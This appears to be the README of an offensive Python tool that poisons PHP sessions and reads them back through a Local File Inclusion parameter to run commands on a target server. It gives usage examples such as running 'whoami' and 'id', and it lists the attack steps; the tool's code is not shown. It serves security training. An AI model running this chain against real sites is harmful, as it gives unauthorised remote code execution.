# PHP Session File Inclusion Study Tool

This educational script demonstrates PHP session manipulation combined with Local File Inclusion vulnerabilities. It modifies session data to include PHP code, then reads the session file through an LFI parameter. For authorized research and training environments only.

## Basic Usage

```powershell
python session_poison.py -u <target_url> [--param PARAM] [--command CMD] [--session-id SID] [--session-file PATH]
```

## Parameters and Their Use Cases
- `-u, --url` (required): The target page URL. Example: `http://target.com/index.php`.
- `-p, --param` (default `language`): Use when the file inclusion parameter has a different name.
- `-c, --command`: Use to run a single operation and exit. Omit this flag for interactive mode.
- `-s, --session-id`: Use when you have an existing PHPSESSID cookie value to reuse.
- `-f, --session-file`: Use when you already know the session file location to skip discovery.

## Usage Examples
- Interactive mode with automatic discovery:
  ```powershell
  python session_poison.py -u http://target.com/index.php
  ```
- Single operation mode:
  ```powershell
  python session_poison.py -u http://target.com/index.php -c "whoami"
  ```
- Custom parameter name:
  ```powershell
  python session_poison.py -u http://target.com/index.php -p page -c "id"
  ```
- Using known session details:
  ```powershell
  python session_poison.py -u http://target.com/index.php -s abc123 -f /var/lib/php/sessions/sess_abc123
  ```

## Process Overview
1. Obtains or uses provided PHPSESSID cookie value.
2. Validates file inclusion behavior with a test payload.
3. Locates session storage path from common directories.
4. Modifies session content to include dynamic PHP code.
5. Accesses the session file through the vulnerable parameter.

## Research Purpose
- Illustrates session manipulation techniques in web applications.
- Demonstrates the relationship between session storage and file inclusion vulnerabilities.
- Designed for controlled environments and security research only.
